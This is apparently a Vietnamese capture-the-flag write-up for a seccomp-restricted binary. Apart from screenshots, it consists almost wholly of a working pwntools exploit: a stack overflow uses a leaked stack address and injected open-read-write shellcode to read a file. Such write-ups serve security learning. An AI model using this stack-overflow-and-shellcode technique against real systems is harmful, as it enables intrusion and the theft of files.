# Phân tích code

<img width="942" height="393" alt="Screenshot 2026-12-19 231222" src="https://github.com/user-attachments/assets/81d9f693-d13b-400a-a196-34011f7909b6" />


# SECCOMP
<img width="953" height="343" alt="Screenshot 2026-12-19 180638" src="https://github.com/user-attachments/assets/9c9a09c1-531d-4fb9-b97b-93aca31f766c" />

# Lớp bảo vệ

# Script
```
#!/usr/bin/env python3

from pwn import *

exe = ELF('main', checksec=False)

context.binary = exe

info = lambda msg: log.info(msg)
s = lambda p, data: p.send(data)
sa = lambda p, msg, data: p.sendafter(msg, data)
sl = lambda p, data: p.sendline(data)
sla = lambda p, msg, data: p.sendlineafter(msg, data)
sn = lambda p, num: p.send(str(num).encode())
sna = lambda p, msg, num: p.sendafter(msg, str(num).encode())
sln = lambda p, num: p.sendline(str(num).encode())
slna = lambda p, msg, num: p.sendlineafter(msg, str(num).encode())

def GDB():
    if args.GDB and not args.REMOTE:
        gdb.attach(p, gdbscript='''

b*read+18
c
''')
        input()

if args.REMOTE:
    p = remote('')
else:
    p = process([exe.path])
GDB()

p.recvuntil(b'mylib.dll ')
stack_leak = int(p.recvuntil(':', drop=True),16)
info("Stack Leak: " + hex(stack_leak))
payload = asm('''
    sub rsp, 0x700
    push 0
    mov rdi, 8392585648256674918
    push rdi

    mov rax, 257
    mov rdi, -100
    mov rsi, rsp
    xor rdx, rdx
    syscall

    mov rdi, rax
    mov rsi, rsp
    mov rdx, 100
    mov rax, 0
    syscall

    mov rdi, 1
    mov rax, 1
    mov rsi, rsp
    mov rdx, 100
    syscall
    ''')

payload = payload.ljust(0x410-8, b'P')
payload += p64(stack_leak)
sa(p, b'OK\n', payload)

p.interactive()
```




